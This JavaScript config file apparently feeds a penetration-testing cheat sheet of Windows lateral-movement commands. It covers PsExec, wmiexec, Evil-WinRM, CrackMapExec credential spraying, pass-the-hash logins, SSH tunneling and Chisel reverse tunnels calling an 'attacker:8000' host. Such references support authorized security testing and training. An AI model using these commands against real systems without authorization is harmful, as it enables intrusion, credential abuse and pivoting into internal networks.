const toolsLateralConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "psexec",
      "name": "PsExec",
      "desc": "Execute commands on remote Windows hosts",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Interactive shell] — psexec \\\\<IP> -u user -p password cmd.exe",
        "[Impacket variant] — psexec.py domain/user:pass@<IP>",
        {
          "c": "---- Options -----"
        },
        "[Run as SYSTEM] — psexec \\\\<IP> -s cmd.exe",
        "[Copy & run binary] — psexec \\\\<IP> -c payload.exe",
        "[Pass the hash] — psexec.py -hashes <LM:NT> domain/user@<IP>"
      ]
    },
    {
      "id": "wmiexec",
      "name": "WMIExec",
      "desc": "Use WMI for remote command execution",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Semi-interactive shell] — wmiexec.py domain/user:pass@<IP>",
        "[Pass the hash] — wmiexec.py -hashes <LM:NT> domain/user@<IP>",
        {
          "c": "---- Options -----"
        },
        "[Run single command] — wmiexec.py domain/user:pass@<IP> \"whoami /all\"",
        "[Blind / no output] — wmiexec.py -nooutput domain/user:pass@<IP>"
      ]
    },
    {
      "id": "evilwinrm-lat",
      "name": "Evil-WinRM",
      "desc": "WinRM shell used for lateral movement",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Connect] — evil-winrm -i <IP> -u user -p password",
        "[Pass the hash] — evil-winrm -i <IP> -u user -H <HASH>",
        {
          "c": "---- Options -----"
        },
        "[Load PowerShell scripts] — evil-winrm -i <IP> -u user -p password -s /path/scripts/",
        "[Load executables] — evil-winrm -i <IP> -u user -p password -e /path/exes/",
        {
          "c": "---- File transfer -----"
        },
        "[Upload] — upload local.txt C:\\Windows\\Temp\\local.txt",
        "[Download] — download C:\\Windows\\Temp\\loot.txt local.txt"
      ]
    },
    {
      "id": "cme-lat",
      "name": "CrackMapExec",
      "desc": "Spray creds and pivot across hosts",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Scan subnet] — crackmapexec smb 10.0.0.0/24 -u user -p password",
        "[Pass the hash] — crackmapexec smb <IP> -u user -H <HASH>",
        {
          "c": "---- Pivot -----"
        },
        "[Execute across subnet] — crackmapexec smb 10.0.0.0/24 -u user -p password -x whoami",
        "[Find local-admin access] — crackmapexec smb 10.0.0.0/24 -u user -p password --local-auth"
      ]
    },
    {
      "id": "ssh-tunnel",
      "name": "SSH tunneling",
      "desc": "Forward ports and pivot through SSH",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Local port forward] — ssh -L 8080:internal:80 user@jumpbox",
        "[Remote port forward] — ssh -R 4444:127.0.0.1:4444 user@jumpbox",
        "[Dynamic (SOCKS proxy)] — ssh -D 1080 user@jumpbox",
        {
          "c": "---- Options -----"
        },
        "[Background, no shell] — ssh -fN -L 8080:internal:80 user@jumpbox",
        "[SSH with key] — ssh -i key.pem -L 8080:internal:80 user@jumpbox",
        "[Route through SOCKS] — proxychains curl http://internal"
      ]
    },
    {
      "id": "chisel",
      "name": "Chisel",
      "desc": "TCP tunneling and reverse proxies",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Start server] — chisel server -p 8000 --reverse",
        "[Reverse tunnel client] — chisel client attacker:8000 R:8080:internal:80",
        {
          "c": "---- Modes -----"
        },
        "[Forward proxy client] — chisel client attacker:8000 8080:internal:80",
        "[SOCKS5 proxy] — chisel client attacker:8000 R:socks",
        {
          "c": "---- Options -----"
        },
        "[Authenticated server] — chisel server -p 8000 --auth user:pass --reverse",
        "[Fingerprint pinning] — chisel client --fingerprint <FP> attacker:8000 R:socks"
      ]
    }
  ]
};
